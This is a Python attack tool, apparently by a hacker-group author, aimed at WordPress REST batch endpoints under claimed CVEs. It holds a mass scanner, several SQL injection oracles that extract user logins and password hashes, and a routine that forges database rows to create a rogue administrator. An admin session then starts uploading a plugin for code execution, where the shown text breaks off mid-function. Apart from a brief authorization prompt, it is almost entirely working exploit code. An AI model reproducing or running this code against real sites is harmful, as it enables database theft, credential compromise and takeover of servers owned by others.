#!/usr/bin/env python3
"""
  ▄▓▒▄▄         ▄▓▒▄▄         ▄▓▒▄▄▄▄       ▄▓▒▄▄         ▄▓▒▄▄
 ▄▄▄▀░▓▒▀▓▒▄   ▄▄▄ ▀▀▀▀▓▒▄  ▐▄▄▄ ▀▀▀▀▓▒▄   ▄▄▄ ▀▀▀▀▓▒▄   ▄▄▄ ▀▀▀▀▓▒▄
▐███▓▐▒▌█▄▄▀▒ ▐███▓████▄▄▀▒ ▐███▓▀▀▀█▄▄▀▒ ▐███▓████▄▄▀▒ ▐███▓████▄▄▀▒
▐▓▓▒░▐▓▌▒▒▓▌░▌▐▓▓▒░▀▀█▒▒▓▌░▌▐▓▓▒░ ▓▌▒▒▓▌░▌▐▓▓▒░▀▀▀▒▒▓▌░▌▐▓▓▒░▀▀▀▒▒▓▌░▌
▐▓▒░█▐▒▌░░░▌▒▌▐▓▒░█▐▌ ░░▀ ▒▌▐▓▒░█ ▀ ▀▀▀   ▐▓▒░█▐▓ ▀▀▀   ▐▓▒░█▐▓ ▀▀▀
▐█▓▓█ ▀ █▓█▌▒▌▐█▓▓█▄▄█▀ ■▀   ▀▀▀▀▀▀▀█▓▄▀▒ ▐█▓▓█▐▒  ▄▓▒▒▌▐█▓▓█▐▒  ▄▓▒▒▌
▐▒▒▒█ ▓ █▒▒▌▓▌▐▒▒▒█■▄▄      ▐████▐▒▌█▒▒▌▓▌▐▒▒▒█▐░ ▄▄▄ ▓▌▐▒▒▒█▐░ ▄▄▄ ▓▌
 ░░░█▄▀▄█░░▐█ ▐░░░█▐▓▓      ▐░░░▐▄▄▄█░░▌▀▌▐░░░▓▄▄▄█▒▒▌▀▌▐░░░▓▄▄▄█▒▒▌▀▌



                    Dev Is Ka01nq || Fsociety
=========================================================================
telegram:fsosia404
discord:kinryy72
tiktok:ka01nq
=========================================================================
"""
from __future__ import annotations

import argparse
import base64
import concurrent.futures as cf
import hashlib
import html as html_mod
import http.cookiejar as cookiejar
import io
import json
import re
import secrets
import shlex
import ssl
import statistics
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
import uuid
import zipfile
from dataclasses import dataclass, field
from typing import Any, Dict, List, Optional, Tuple

# ───────────────────────────── constants ──────────────────────────────────────
UA = "Wpscc/1.0"
TIMEOUT = 15
DEFAULT_DELAY = 0.15
DEFAULT_TIMEOUT = 15
_SH = "Wpscc"
_CWD = "__Wpscc_cwd__"
_TTY = sys.stdout.isatty()

_PRIMER = {"method": "POST", "path": "///"}
_POST_DATE = "2020-01-01 00:00:00"
_OEMBED_ARGS = 'a:2:{s:5:"width";s:3:"500";s:6:"height";s:3:"750";}'
_MARKER_CODES = ("parse_path_failed", "block_cannot_read", "rest_batch_not_allowed")

BANNER = r"""
  ▄▓▒▄▄         ▄▓▒▄▄         ▄▓▒▄▄▄▄       ▄▓▒▄▄         ▄▓▒▄▄
 ▄▄▄▀░▓▒▀▓▒▄   ▄▄▄ ▀▀▀▀▓▒▄  ▐▄▄▄ ▀▀▀▀▓▒▄   ▄▄▄ ▀▀▀▀▓▒▄   ▄▄▄ ▀▀▀▀▓▒▄
▐███▓▐▒▌█▄▄▀▒ ▐███▓████▄▄▀▒ ▐███▓▀▀▀█▄▄▀▒ ▐███▓████▄▄▀▒ ▐███▓████▄▄▀▒
▐▓▓▒░▐▓▌▒▒▓▌░▌▐▓▓▒░▀▀█▒▒▓▌░▌▐▓▓▒░ ▓▌▒▒▓▌░▌▐▓▓▒░▀▀▀▒▒▓▌░▌▐▓▓▒░▀▀▀▒▒▓▌░▌
▐▓▒░█▐▒▌░░░▌▒▌▐▓▒░█▐▌ ░░▀ ▒▌▐▓▒░█ ▀ ▀▀▀   ▐▓▒░█▐▓ ▀▀▀   ▐▓▒░█▐▓ ▀▀▀
▐█▓▓█ ▀ █▓█▌▒▌▐█▓▓█▄▄█▀ ■▀   ▀▀▀▀▀▀▀█▓▄▀▒ ▐█▓▓█▐▒  ▄▓▒▒▌▐█▓▓█▐▒  ▄▓▒▒▌
▐▒▒▒█ ▓ █▒▒▌▓▌▐▒▒▒█■▄▄      ▐████▐▒▌█▒▒▌▓▌▐▒▒▒█▐░ ▄▄▄ ▓▌▐▒▒▒█▐░ ▄▄▄ ▓▌
 ░░░█▄▀▄█░░▐█ ▐░░░█▐▓▓      ▐░░░▐▄▄▄█░░▌▀▌▐░░░▓▄▄▄█▒▒▌▀▌▐░░░▓▄▄▄█▒▒▌▀▌




                    Dev Is Ka01nq || Fsociety
=========================================================================
telegram:fsosia404
discord:kinryy72
tiktok:ka01nq
=========================================================================
"""


# ───────────────────────────── output helpers ─────────────────────────────────
def _c(code: str, t: str) -> str:
    return f"\033[{code}m{t}\033[0m" if _TTY else t

def info(m): print(f"[*] {m}")
def good(m): print(_c("32", f"[+] {m}"))
def bad(m):  print(_c("31", f"[-] {m}"))
def warn(m): print(_c("33", f"[!] {m}"))

def _banner():
    sys.stderr.write(BANNER + "\n")

def _hex(t: str) -> str:
    return "''" if t == "" else "0x" + t.encode().hex()

def _prog(t):
    sys.stdout.write("\r\033[K    " + t)
    sys.stdout.flush()

def _clear():
    if _TTY:
        sys.stdout.write("\r\033[K")
        sys.stdout.flush()

def _is_local(url):
    host = urllib.parse.urlparse(url).hostname or ""
    return host in ("localhost", "127.0.0.1", "::1", "[::1]")


def _parse_headers(raw: list) -> dict:
    """Convert a list of 'Key: Value' strings into a dict."""
    out = {}
    for item in (raw or []):
        k, _, v = item.partition(":")
        if k.strip():
            out[k.strip()] = v.strip()
    return out

def _confirm_authorization(url, action):
    sys.stderr.write(
        "\n[!] authorization check\n"
        "    about to %s\n"
        "    target: %s\n"
        "    this executes code and changes state on the target -- only continue\n"
        "    if you own it or have explicit written authorization to test it.\n"
        % (action, url))
    try:
        ans = input("    proceed? [y/N] ").strip().lower()
    except (EOFError, KeyboardInterrupt):
        sys.stderr.write("\n")
        return False
    return ans in ("y", "yes")


def _http_req(url, method="GET", data=None):
    headers = {"User-Agent": UA}
    if data:
        headers["Content-Type"] = "application/json"
    req = urllib.request.Request(url, method=method, data=data, headers=headers)
    try:
        with urllib.request.urlopen(req, timeout=TIMEOUT) as r:
            return r.status, r.read(100000).decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        body = e.read(100000).decode("utf-8", "replace") if e.fp else ""
        return e.code, body
    except Exception:
        return None, None


# ───────────────────────────── _KeepPost ──────────────────────────────────────
class _KeepPost(urllib.request.HTTPRedirectHandler):
    """Follow redirects but PRESERVE the POST method and body."""
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        if req.get_method() == "POST" and code in (301, 302, 303, 307, 308):
            hdrs = {k: v for k, v in req.header_items()
                    if k.lower() != "content-length"}
            return urllib.request.Request(newurl, data=req.data, headers=hdrs,
                                          origin_req_host=req.origin_req_host,
                                          unverifiable=True, method="POST")
        return super().redirect_request(req, fp, code, msg, headers, newurl)


# ───────────────────────────── version checking ───────────────────────────────
def _vkey(ver):
    head, _, tail = ver.partition("-")
    nums = [int(x) for x in re.findall(r"\d+", head)[:3]]
    while len(nums) < 3:
        nums.append(0)
    stage, sub = 3, 0
    tl = tail.lower()
    if tl.startswith("alpha"):
        stage = 0
    elif tl.startswith("beta"):
        stage = 1
    elif tl.startswith("rc"):
        stage = 2
    if tail:
        m = re.search(r"\d+", tail)
        sub = int(m.group()) if m else 0
    return tuple(nums) + (stage, sub)


def affected(ver):
    if not ver:
        return None
    k = _vkey(ver)
    if ((6, 9, 0, 0, 0) <= k < (6, 9, 5, 3, 0)
            or (7, 0, 0, 0, 0) <= k < (7, 0, 2, 3, 0)
            or (7, 1, 0, 0, 0) <= k < (7, 1, 0, 1, 2)):
        return ("RCE", "CVE-2026-63030 (+ CVE-2026-60137)")
    if (6, 8, 0, 0, 0) <= k < (6, 8, 6, 3, 0):
        return ("SQLi", "CVE-2026-60137")
    return None


# ───────────────────────────── scan mode ──────────────────────────────────────
def scan_host(host):
    base = (host if "://" in host else "https://" + host).rstrip("/")
    status, body = _http_req(base + "/")
    if status is None:
        return {"host": host, "verdict": "unreachable"}
    m = re.search(r'name="generator" content="WordPress ([^"]+)"', body or "")
    ver = m.group(1).strip() if m else None
    _, batch = _http_req(base + "/?rest_route=/batch/v1", "POST", b"{}")
    route = bool(batch) and ("rest_missing_callback_param" in batch or "rest_invalid_param" in batch)
    hit = affected(ver)
    sev, cve = hit if hit else (None, None)
    if hit and route:
        verdict = f"VULNERABLE ({sev}, {cve})"
    elif hit:
        verdict = f"version-affected ({sev}, {cve}), route unconfirmed"
    elif ver:
        verdict = "not affected"
    else:
        verdict = "wordpress not detected"
    return {"host": host, "version": ver, "batch_route": route,
            "severity": sev, "cve": cve, "verdict": verdict}


def cmd_scan(args):
    targets = list(args.hosts)
    if args.file:
        with open(args.file) as f:
            targets += [l.strip() for l in f if l.strip() and not l.startswith("#")]
    if not targets:
        bad("provide one or more hosts, or -f hosts.txt")
        return 2
    info("scanning %d host(s) for Wpscc exposure ..." % len(targets))
    with cf.ThreadPoolExecutor(max_workers=args.threads) as ex:
        results = list(ex.map(scan_host, targets))
    if args.json:
        print(json.dumps(results, indent=2))
    else:
        for r in results:
            ver = "  [%s]" % r["version"] if r.get("version") else ""
            print("%-40s %s%s" % (r["host"], r["verdict"], ver))
    return 0


# ══════════════════════════════════════════════════════════════════════════════
# HTTP + batch payloads
# ══════════════════════════════════════════════════════════════════════════════
@dataclass
class Resp:
    status: int
    elapsed: float
    body: str
    def json(self) -> Any:
        return json.loads(self.body)


def _safe(r: Resp):
    try:
        return r.json()
    except ValueError:
        return {}


def _walk(v, out):
    if isinstance(v, dict):
        if v.get("code") in _MARKER_CODES:
            out.add(v["code"])
        for x in v.values():
            _walk(x, out)
    elif isinstance(v, list):
        for x in v:
            _walk(x, out)


class Client:
    def __init__(self, base: str, *, timeout: float = 30.0,
                 rest_route: Optional[bool] = None,
                 proxy: Optional[str] = None,
                 headers: Optional[Dict[str, str]] = None):
        self.base = base.rstrip("/")
        self.timeout = timeout
        self.rest_route = rest_route
        self._proxy = proxy
        self._extra_headers = headers or {}
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        handlers = [urllib.request.HTTPSHandler(context=ctx),
                    urllib.request.HTTPCookieProcessor(cookiejar.CookieJar())]
        if proxy:
            handlers.append(urllib.request.ProxyHandler({"http": proxy, "https": proxy}))
        else:
            handlers.append(urllib.request.ProxyHandler({}))
        self._opener = urllib.request.build_opener(*handlers)
        self._opener.addheaders = [("User-Agent", UA)]

    def _endpoint(self, rr: bool) -> str:
        return f"{self.base}/?rest_route=/batch/v1" if rr else f"{self.base}/wp-json/batch/v1"

    def resolve(self) -> None:
        if self.rest_route is not None:
            return
        for rr in (False, True):
            try:
                r = self._raw(self._endpoint(rr), {"requests": []})
                if r.status == 200:
                    self.rest_route = rr
                    return
            except OSError:
                pass
        self.rest_route = True

    def _raw(self, url: str, payload: dict) -> Resp:
        data = json.dumps(payload).encode()
        hdrs = {"Content-Type": "application/json",
                "Accept": "application/json"}
        hdrs.update(self._extra_headers)
        req = urllib.request.Request(url, data=data, headers=hdrs, method="POST")
        t = time.monotonic()
        try:
            r = self._opener.open(req, timeout=self.timeout)
            return Resp(r.status, time.monotonic() - t,
                        r.read().decode("utf-8", "replace"))
        except urllib.error.HTTPError as e:
            return Resp(e.code, time.monotonic() - t,
                        e.read().decode("utf-8", "replace"))

    def post(self, payload: dict) -> Resp:
        self.resolve()
        return self._raw(self._endpoint(self.rest_route), payload)

    def rest_get(self, route: str, query: Dict[str, str]) -> Any:
        self.resolve()
        if self.rest_route:
            url = f"{self.base}/?" + urllib.parse.urlencode({"rest_route": route, **query})
        else:
            url = f"{self.base}/wp-json{route}?" + urllib.parse.urlencode(query)
        r = self._opener.open(urllib.request.Request(url), timeout=self.timeout)
        return json.loads(r.read().decode("utf-8", "replace"))

    @staticmethod
    def _nested(inner_requests: List[dict]) -> dict:
        return {"requests": [
            _PRIMER,
            {"method": "POST", "path": "/wp/v2/posts", "body": {"requests": inner_requests}},
            {"method": "POST", "path": "/batch/v1", "body": {"requests": []}},
        ]}

    def inject(self, author_not_in: str) -> Resp:
        enc = urllib.parse.quote(author_not_in, safe="")
        inner = [_PRIMER,
                 {"method": "GET", "path": f"/wp/v2/users?author_exclude={enc}"},
                 {"method": "GET", "path": "/wp/v2/posts"}]
        return self.post(self._nested(inner))

    def union_inject(self, author_not_in: str) -> Resp:
        q = urllib.parse.urlencode({"author_exclude": author_not_in,
                                    "orderby": "none", "per_page": "500"})
        inner = [_PRIMER,
                 {"method": "GET", "path": "/wp/v2/posts/999999?" + q},
                 {"method": "GET", "path": "/wp/v2/posts"}]
        return self.post(self._nested(inner))

    def render_union(self, rows: List[str], tail: Optional[List[dict]] = None) -> Resp:
        union = "1) AND 1=0 UNION ALL SELECT " + " UNION ALL SELECT ".join(rows) + " -- -"
        q = urllib.parse.urlencode({"author_exclude": union, "per_page": "-1",
                                    "orderby": "none", "context": "view"})
        inner = [_PRIMER,
                 {"method": "GET", "path": "/wp/v2/widgets?" + q},
                 {"method": "GET", "path": "/wp/v2/posts"}]
        if tail:
            inner.extend(tail)
        old, self.timeout = self.timeout, max(self.timeout, 60)
        try:
            return self.post(self._nested(inner))
        finally:
            self.timeout = old

    @staticmethod
    def rows(resp: Resp) -> Optional[list]:
        try:
            body = resp.json()["responses"][1]["body"]["responses"][1]["body"]
        except (KeyError, IndexError, TypeError, ValueError):
            return None
        return body if isinstance(body, list) else None

    def confusion(self) -> bool:
        r = self.post({"requests": [
            _PRIMER,
            {"method": "POST", "path": "/wp/v2/posts"},
            {"method": "POST", "path": "/wp/v2/block-renderer/core/archives"},
            {"method": "POST", "path": "/batch/v1", "body": {"requests": []}},
        ]})
        codes = set()
        _walk(r.body and _safe(r), codes)
        return all(c in codes for c in _MARKER_CODES)


# ══════════════════════════════════════════════════════════════════════════════
# Direct sink client (6.8.x facilitated SQLi, e.g. plugin/theme forwarding
# author__not_in directly into WP_Query without int-cast)
# ══════════════════════════════════════════════════════════════════════════════

class DirectClient:
    """Sends author__not_in payload directly to a facilitating endpoint.
    Used for WordPress 6.8.x where the batch route coerces to int array.
    A plugin or theme that forwards the raw param into WP_Query['author__not_in']
    is the target sink.

    Supports custom headers via the `headers` dict (wired from -H flags).
    Boolean mode when true_contains is set; otherwise time-based via SLEEP.
    """

    def __init__(self, base_url: str, endpoint: str, param: str, *,
                 timeout: float = DEFAULT_TIMEOUT,
                 proxy: Optional[str] = None,
                 headers: Optional[Dict[str, str]] = None,
                 true_contains: Optional[str] = None):
        self.base_url = base_url.rstrip("/")
        self.endpoint = endpoint if endpoint.startswith("/") else "/" + endpoint
        self.param = param
        self.timeout = timeout
        self.true_contains = true_contains
        self._extra_headers = headers or {}
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        handlers = [urllib.request.HTTPSHandler(context=ctx)]
        if proxy:
            handlers.append(urllib.request.ProxyHandler({"http": proxy, "https": proxy}))
        self._opener = urllib.request.build_opener(*handlers)

    def inject(self, author_not_in: str) -> Resp:
        sep = "&" if "?" in self.endpoint else "?"
        url = (f"{self.base_url}{self.endpoint}{sep}{self.param}="
               + urllib.parse.quote(author_not_in, safe=""))
        hdrs = {"User-Agent": UA, "Accept": "text/html,*/*"}
        hdrs.update(self._extra_headers)
        req = urllib.request.Request(url, headers=hdrs)
        t = time.monotonic()
        try:
            r = self._opener.open(req, timeout=self.timeout)
            return Resp(r.status, time.monotonic() - t,
                        r.read().decode("utf-8", "replace"))
        except urllib.error.HTTPError as e:
            return Resp(e.code, time.monotonic() - t,
                        e.read().decode("utf-8", "replace"))
        except OSError as e:
            return Resp(0, time.monotonic() - t, str(e))

    def rows(self, response: Resp) -> Optional[list]:
        if self.true_contains and self.true_contains in response.body:
            return [1]
        return None


class DirectBlindSQLi:
    """Blind oracle for DirectClient — boolean (true_contains) or time-based (SLEEP)."""

    def __init__(self, client: DirectClient, *,
                 sleep: float = 4.0, repeats: int = 1):
        self.client = client
        self.sleep = sleep
        self.repeats = repeats
        self.requests = 0
        self._boolean_mode = client.true_contains is not None
        self._cutoff = None

    def _true(self, condition: str) -> bool:
        payload = f"0) AND ({condition})-- -"
        r = self.client.inject(payload)
        self.requests += 1
        if self._boolean_mode:
            return self.client.rows(r) is not None
        else:
            return r.elapsed > self.sleep * 0.8

    def confirm(self) -> bool:
        return self._true("1=1") and not self._true("1=0")

    def calibrate(self, rounds: int = 3):
        if self._boolean_mode:
            return
        fast = statistics.median(self._time_probe("1=0") for _ in range(rounds))
        slow = statistics.median(self._time_probe("1=1") for _ in range(rounds))
        self._cutoff = (fast + slow) / 2

    def _time_probe(self, condition: str) -> float:
        payload = f"0) AND (SELECT IF(({condition}),SLEEP({self.sleep}),0))-- -"
        t0 = time.monotonic()
        self.client.inject(payload)
        self.requests += 1
        return time.monotonic() - t0

    def yes(self, condition: str) -> bool:
        if self._boolean_mode:
            return self._true(condition)
        else:
            if self._cutoff is None:
                self.calibrate()
            if self.repeats == 1:
                elapsed = self._time_probe(condition)
            else:
                elapsed = statistics.median(self._time_probe(condition) for _ in range(self.repeats))
            return elapsed > self._cutoff

    def length(self, value: str, cap: int = 128) -> int:
        low, high = 0, cap
        while low < high:
            mid = (low + high + 1) // 2
            if self.yes("CHAR_LENGTH(%s) >= %d" % (value, mid)):
                low = mid
            else:
                high = mid - 1
        return low

    def extract(self, expr: str, cap: int = 128, on_char=None) -> str:
        value = "COALESCE((%s),0x00)" % expr
        n = self.length(value, cap)
        out = ""
        for pos in range(1, n + 1):
            lo, hi = 0, 255
            while lo < hi:
                mid = (lo + hi + 1) // 2
                if self.yes("ASCII(SUBSTRING(%s,%d,1)) >= %d" % (value, pos, mid)):
                    lo = mid
                else:
                    hi = mid - 1
            out += chr(lo)
            if on_char:
                on_char(out)
        return out

    def preset(self, name: str) -> str:
        p = "wp_"
        presets = {
            "version": "@@version",
            "database": "DATABASE()",
            "db_user": "CURRENT_USER()",
            "users": ("SELECT CONCAT_WS(0x3a,user_login,user_pass) "
                      "FROM %susers ORDER BY ID ASC LIMIT 1" % p),
            "siteurl": ("SELECT option_value FROM %soptions "
                        "WHERE option_name=0x7369746575726c LIMIT 1" % p),
        }
        if name not in presets:
            raise KeyError(name)
        return presets[name]


# ══════════════════════════════════════════════════════════════════════════════
# SQL injection oracles
# ══════════════════════════════════════════════════════════════════════════════

class ContentBlindSQLi:
    """Content-based blind: get_items() returns rows only when the boolean holds."""
    def __init__(self, client: Client):
        self.client = client
        self.requests = 0

    def confirm(self) -> bool:
        return self._true("1=1") and not self._true("1=2")

    def _true(self, cond: str) -> bool:
        self.requests += 1
        return bool(self.client.rows(self.client.inject(f"0) AND ({cond})-- -")))

    def extract(self, expr: str, *, max_length: int = 128, on_char=None) -> str:
        out = []
        for pos in range(1, max_length + 1):
            probe = f"ASCII(SUBSTRING(COALESCE(({expr}),''),{pos},1))"
            if not self._true(f"{probe} > 0"):
                break
            lo, hi = 32, 126
            while lo < hi:
                mid = (lo + hi) // 2
                if self._true(f"{probe} > {mid}"):
                    lo = mid + 1
                else:
                    hi = mid
            out.append(chr(lo))
            if on_char:
                on_char("".join(out))
        return "".join(out)

    def integer(self, expr: str) -> int:
        t = self.extract(f"SELECT ({expr})").strip()
        if not t.lstrip("-").isdigit():
            raise ValueError(f"expected int from {expr!r}, got {t!r}")
        return int(t)


class UnionSQLi:
    """In-band: forge one fake wp_posts row, read its reflected post_title in one request."""
    _COLUMNS, _TITLE_COL = 23, 6
    _RE = re.compile(r"\|\|([0-9A-Fa-f]*)\|\|")
    _PUBLISH, _POST = _hex("publish"), _hex("post")
    _DATE = _hex(_POST_DATE)

    def __init__(self, client: Client):
        self.client = client
        self.requests = 0

    def available(self) -> bool:
        return self._read("SELECT 0x4f4b") == "OK"

    def extract(self, expr: str) -> str:
        return self._read(expr) or ""

    def integer(self, expr: str) -> int:
        t = (self._read(f"SELECT ({expr})") or "").strip()
        if not t.lstrip("-").isdigit():
            raise ValueError(f"expected int from {expr!r}, got {t!r}")
        return int(t)

    def _read(self, expr: str) -> Optional[str]:
        self.requests += 1
        resp = self.client.union_inject(f"0) UNION SELECT {self._cols(expr)}-- -")
        m = self._RE.search(resp.body)
        if not m:
            return None
        digits = m.group(1)
        if len(digits) % 2:
            digits = digits[:-1]
        try:
            return bytes.fromhex(digits).decode("utf-8", "replace")
        except ValueError:
            return None

    def _cols(self, expr: str) -> str:
        cols = []
        for i in range(1, self._COLUMNS + 1):
            if i == 1:
                cols.append("999999")
            elif i in (3, 4, 15, 16):
                cols.append(self._DATE)
            elif i == self._TITLE_COL:
                cols.append(f"CONCAT(0x7c7c,HEX(CAST(({expr})AS CHAR)),0x7c7c)")
            elif i == 8:
                cols.append(self._PUBLISH)
            elif i == 21:
                cols.append(self._POST)
            else:
                cols.append(str(i))
        return ",".join(cols)


class TimeBlindSQLi:
    """Time-based blind SLEEP oracle"""
    def __init__(self, base_url, prefix="wp_", delay=DEFAULT_DELAY,
                 timeout=DEFAULT_TIMEOUT, repeats=1):
        self.url = base_url.rstrip("/") + "/?rest_route=/batch/v1"
        self.prefix = prefix
        self.delay = delay
        self.timeout = timeout
        self.repeats = repeats
        self.cutoff = None

    def _payload(self, condition):
        inject = "SELECT IF((%s),SLEEP(%s),0)" % (condition, self.delay)
        query = urllib.parse.urlencode({"author_exclude": inject})
        return {
            "requests": [
                {"method": "POST", "path": "http://:"},
                {"method": "POST", "path": "/wp/v2/posts", "body": {
                    "requests": [
                        {"method": "GET", "path": "http://:"},
                        {"method": "GET", "path": "/wp/v2/categories?" + query},
                        {"method": "GET", "path": "/wp/v2/posts"},
                    ]}},
                {"method": "POST", "path": "/batch/v1"},
            ]
        }

    def _once(self, condition):
        data = json.dumps(self._payload(condition)).encode()
        req = urllib.request.Request(
            self.url, data=data,
            headers={"Content-Type": "application/json"}, method="POST")
        start = time.perf_counter()
        try:
            with urllib.request.urlopen(req, timeout=self.timeout) as resp:
                resp.read()
        except Exception:
            pass
        return time.perf_counter() - start

    def probe(self, condition):
        if self.repeats == 1:
            return self._once(condition)
        return statistics.median(self._once(condition) for _ in range(self.repeats))

    def calibrate(self, rounds=3):
        fast = statistics.median(self.probe("1=0") for _ in range(rounds))
        slow = statistics.median(self.probe("1=1") for _ in range(rounds))
        self.cutoff = (fast + slow) / 2
        return fast, slow

    def yes(self, condition):
        if self.cutoff is None:
            self.calibrate()
        return self.probe(condition) > self.cutoff

    def length(self, value, cap=128):
        low, high = 0, cap
        while low < high:
            mid = (low + high + 1) // 2
            if self.yes("CHAR_LENGTH(%s) >= %d" % (value, mid)):
                low = mid
            else:
                high = mid - 1
        return low

    def extract(self, expr, cap=128, on_char=None):
        value = "COALESCE((%s),0x00)" % expr
        n = self.length(value, cap)
        out = ""
        for pos in range(1, n + 1):
            lo, hi = 0, 255
            while lo < hi:
                mid = (lo + hi + 1) // 2
                cond = "ASCII(SUBSTRING(%s,%d,1)) >= %d" % (value, pos, mid)
                if self.yes(cond):
                    lo = mid
                else:
                    hi = mid - 1
            out += chr(lo)
            if on_char:
                on_char(out)
        return out

    def preset(self, name):
        p = self.prefix
        presets = {
            "version": "@@version",
            "database": "DATABASE()",
            "db_user": "CURRENT_USER()",
            "users": ("SELECT CONCAT_WS(0x3a,user_login,user_pass) "
                      "FROM %susers ORDER BY ID ASC LIMIT 1" % p),
            "siteurl": ("SELECT option_value FROM %soptions "
                        "WHERE option_name=0x7369746575726c LIMIT 1" % p),
        }
        if name not in presets:
            raise KeyError(name)
        return presets[name]


# ══════════════════════════════════════════════════════════════════════════════
# post-auth RCE: AdminCreator + AdminSession
# ══════════════════════════════════════════════════════════════════════════════

def _post_row(row_id: int, *, body="", title="", status="publish", slug="",
              parent=0, kind="post", author=1) -> str:
    return ",".join([
        str(row_id), str(author), _hex(_POST_DATE), _hex(_POST_DATE), _hex(body), _hex(title),
        "''", _hex(status), _hex("closed"), _hex("closed"), "''", _hex(slug), "''", "''",
        _hex(_POST_DATE), _hex(_POST_DATE), "''", str(parent), "''", "0", _hex(kind), "''", "0",
    ])


@dataclass
class CreatedAdmin:
    username: str
    password: str
    email: str
    source_admin_id: int


class AdminCreator:
    _NAV_URL = "https://example.invalid/"

    def __init__(self, client: Client):
        self.client = client

    def create(self) -> CreatedAdmin:
        u = UnionSQLi(self.client)
        if not u.available():
            raise RuntimeError("UNION fake-post primitive unavailable (patched, or object cache on)")
        nonce = secrets.token_hex(6)
        prefix = self._prefix(u)
        admin_id = self._admin_id(u, prefix)
        embeds = self._loopback_urls(nonce)
        self._prime_oembed(embeds)
        backing = self._oembed_ids(u, f"{prefix}posts", embeds)
        name = f"bwp_{nonce}"
        pwd = f"Bwp!{secrets.token_urlsafe(15)}"
        email = f"{name}@Wpscc.invalid"
        graph = _PoisonGraph(backing, admin_id)
        rows = graph.rows(self._changeset(graph.nav_item_id, admin_id), embeds[1])
        body = {"username": name, "password": pwd, "email": email, "roles": ["administrator"]}
        self.client.render_union(rows, tail=[
            {"method": "POST", "path": "/wp/v2/users", "body": body},
            {"method": "POST", "path": "/wp/v2/users", "body": body},
        ])
        return CreatedAdmin(name, pwd, email, admin_id)

    def _prefix(self, u: UnionSQLi) -> str:
        t = u.extract("SELECT TABLE_NAME FROM INFORMATION_SCHEMA.TABLES WHERE TABLE_SCHEMA=DATABASE() "
                      "AND RIGHT(TABLE_NAME,6)=0x5f706f737473 ORDER BY CHAR_LENGTH(TABLE_NAME),TABLE_NAME LIMIT 1")
        if not re.fullmatch(r"[A-Za-z0-9_$]+", t or ""):
            raise RuntimeError("could not recover wp_posts table name")
        return t[:-5]

    def _admin_id(self, u: UnionSQLi, prefix: str) -> int:
        cap = _hex(prefix + "capabilities")
        ser = _hex('s:13:"administrator";b:1;')
        aid = u.integer(f"SELECT u.ID FROM `{prefix}users` u JOIN `{prefix}usermeta` m ON m.user_id=u.ID "
                        f"WHERE m.meta_key={cap} AND INSTR(m.meta_value,{ser})>0 ORDER BY u.ID LIMIT 1")
        if aid < 1:
            raise RuntimeError("no existing administrator found")
        return aid

    def _loopback_urls(self, nonce: str) -> List[str]:
        posts = self.client.rest_get("/wp/v2/posts", {"per_page": "1", "_fields": "link"})
        if not posts or not posts[0].get("link"):
            raise RuntimeError("no public post link for oEmbed seed")
        s = urllib.parse.urlsplit(posts[0]["link"])
        return [urllib.parse.urlunsplit((s.scheme, s.netloc, s.path, s.query, f"{nonce}{i}"))
                for i in range(3)]

    def _prime_oembed(self, embeds: List[str]) -> None:
        content = "".join(f'[embed width="500" height="750"]{u}[/embed]' for u in embeds)
        self.client.render_union([_post_row(0, body=content, title="seed", slug="seed")])

    def _oembed_ids(self, u: UnionSQLi, posts_table: str, embeds: List[str]) -> List[int]:
        ids = []
        for url in embeds:
            key = hashlib.md5((url + _OEMBED_ARGS).encode()).hexdigest()
            ids.append(u.integer(
                f"SELECT ID FROM `{posts_table}` WHERE post_type=0x6f656d6265645f6361636865 "
                f"AND post_name=0x{key.encode().hex()} ORDER BY ID DESC LIMIT 1"))
        if any(i < 1 for i in ids) or len(set(ids)) != 3:
            raise RuntimeError(f"could not recover 3 unique oEmbed cache IDs: {ids}")
        return ids

    def _changeset(self, nav_item_id: int, user_id: int) -> str:
        return json.dumps({f"nav_menu_item[{nav_item_id}]": {
            "type": "nav_menu_item", "user_id": user_id, "value": {
                "object_id": 0, "object": "", "menu_item_parent": 0, "position": 0,
                "type": "custom", "title": "generated", "url": self._NAV_URL,
                "target": "", "attr_title": "", "description": "",
                "classes": "", "xfn": "", "status": "publish",
                "nav_menu_term_id": 0, "_invalid": False}}}, separators=(",", ":"))


@dataclass
class _PoisonGraph:
    cache_ids: List[int]
    admin_id: int

    def __post_init__(self):
        self.outer_id = 1800000000 + secrets.randbelow(100000000)
        self.nav_item_id = self.outer_id + 1
        self.inner_id = self.outer_id + 2
        self.changeset_id, self.cache_id, self.request_id = self.cache_ids

    def rows(self, changeset: str, trigger_url: str) -> List[str]:
        return [
            _post_row(0, body=f'[embed width="500" height="750"]{trigger_url}[/embed]',
                      title="trigger", slug="trigger"),
            _post_row(self.changeset_id, body=changeset, title="changeset", status="future",
                      slug=str(uuid.uuid4()), parent=self.outer_id, kind="customize_changeset"),
            _post_row(self.outer_id, body="outer", title="outer", status="draft",
                      slug="outer", parent=self.changeset_id),
            _post_row(self.cache_id, title="cache", slug="cache", parent=self.changeset_id),
            _post_row(self.nav_item_id, body="nav", title="nav", slug="nav",
                      parent=self.request_id, kind="nav_menu_item"),
            _post_row(self.request_id, body="parse", title="parse", status="parse",
                      slug="parse", parent=self.inner_id, kind="request"),
            _post_row(self.inner_id, body="inner", title="inner", status="draft",
                      slug="inner", parent=self.request_id),
        ]


class AdminSession:
    def __init__(self, base: str, *, timeout: float = 25.0):
        self.base = base.rstrip("/")
        self.timeout = timeout
        self._slug = "Wpscc_" + secrets.token_hex(4)
        self._token = secrets.token_hex(16)
        self._jar = cookiejar.CookieJar()
        self._opener = urllib.request.build_opener(
            urllib.request.HTTPCookieProcessor(self._jar))
        self._opener.addheaders = [("User-Agent", UA)]

    def login(self, user: str, pw: str) -> bool:
        self._get("/wp-login.php")
        self._post("/wp-login.php", {"log": user, "pwd": pw, "wp-submit": "Log In",
                                     "redirect_to": f"{self.base}/wp-admin/", "testcookie": "1"})
        return any(c.name.startswith("wordpress_logged_in") for c in self._jar)

    def deploy(self) -> str:
        page = self._get("/wp-admin/plugin-install.php?tab=upload")
        nonce = self._nonce(page)
        if not nonce:
            raise RuntimeError("plugin-upload nonce not found (bad creds?)")
        body, ctype = self._multipart(
